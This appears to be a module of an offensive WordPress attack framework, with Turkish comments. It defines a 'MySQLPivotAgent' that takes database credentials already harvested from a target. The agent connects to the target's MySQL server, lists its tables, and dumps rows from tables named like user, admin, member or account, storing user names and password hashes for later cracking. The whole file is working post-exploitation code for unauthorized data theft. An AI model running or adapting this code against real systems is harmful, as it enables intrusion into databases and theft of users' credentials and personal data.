# agents/tier18.py — MySQL pivot: bulunan creds ile DB baglantisi + veri cekme
import sys, re
dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent

try:
    import pymysql
except Exception:
    pymysql = None


class MySQLPivotAgent(Agent):
    name = "MySQLPivotAgent"
    def followup(self, bus, http):
        if pymysql is None:
            bus.log("  [mysql] pymysql yok -> atlandi (pip install pymysql)")
            return
        if bus.data.get("_mysql_pivot_done"): return
        bus.data["_mysql_pivot_done"] = True
        seen = set()

        def gv(raw, *keys):
            for k in keys:
                for rk in raw:
                    if str(rk).upper() == k:
                        return raw[rk]
            return None

        for c in (bus.data.get("creds") or []):
            raw = c.get("raw") or {}
            host = gv(raw, "DB_HOST", "MYSQL_HOST", "HOST") or getattr(bus, "domain", None) or getattr(bus, "host", None)
            if host in ("localhost", "127.0.0.1", "::1"):
                host = getattr(bus, "domain", None) or getattr(bus, "host", None)
            user = gv(raw, "DB_USER", "MYSQL_USER", "USER", "USERNAME")
            pw = gv(raw, "DB_PASSWORD", "DB_PASS", "MYSQL_PASSWORD", "PASSWORD")
            dbn = gv(raw, "DB_NAME", "MYSQL_DATABASE", "DATABASE")
            if not host or not user or not pw:
                continue
            host = str(host); port = 3306
            if ":" in host:
                try:
                    host, ps = host.split(":", 1); port = int(ps)
                except Exception:
                    pass
            key = (host, user, pw, dbn)
            if key in seen: continue
            seen.add(key)
            try:
                conn = pymysql.connect(host=host, port=port, user=str(user), password=str(pw),
                                       database=str(dbn) if dbn else None,
                                       connect_timeout=6, read_timeout=10)
            except Exception:
                continue
            try:
                cur = conn.cursor()
                cur.execute("SHOW TABLES")
                tables = [r[0] for r in cur.fetchall()]
                bus.add_finding("MySQL pivot baglantisi", "High", getattr(bus, "target", ""),
                    detail="host=%s user=%s db=%s tables=%d" % (host, user, dbn or "-", len(tables)),
                    evidence=",".join(str(t) for t in tables[:12]),
                    exploited=True, confidence="kesin", how="pymysql db pivot",
                    category="DB", verification=["db_connect"])
                for t in tables:
                    if re.search(r'user|admin|member|account', str(t), re.I):
                        try:
                            cur.execute("SELECT * FROM `%s` LIMIT 10" % t)
                            cols = [d[0] for d in cur.description]
                            rows = cur.fetchall()
                            if rows:
                                rowd = [dict(zip(cols, r)) for r in rows[:10]]
                                for _rd in rowd:
                                    _ul = next((str(v) for k, v in _rd.items() if re.search(r'user|login', str(k), re.I)), None)
                                    _ph = next((str(v) for k, v in _rd.items() if re.search(r'pass', str(k), re.I)), None)
                                    if _ph: bus.data.setdefault("wp_hashes", []).append({"user": _ul, "hash": _ph})
                                ev = str([dict(zip(cols, r)) for r in rows[:3]])[:400]
                                bus.add_finding("MySQL pivot: %s dump" % t, "Critical", getattr(bus, "target", ""),
                                    detail="rows=%d cols=%s" % (len(rows), ",".join(cols[:8])),
                                    evidence=ev, exploited=True, confidence="kesin",
                                    how="pymysql select", category="DB",
                                    verification=["db_connect", "data_extraction"])
                        except Exception:
                            pass
                try: conn.close()
                except Exception: pass
            except Exception:
                try: conn.close()
                except Exception: pass
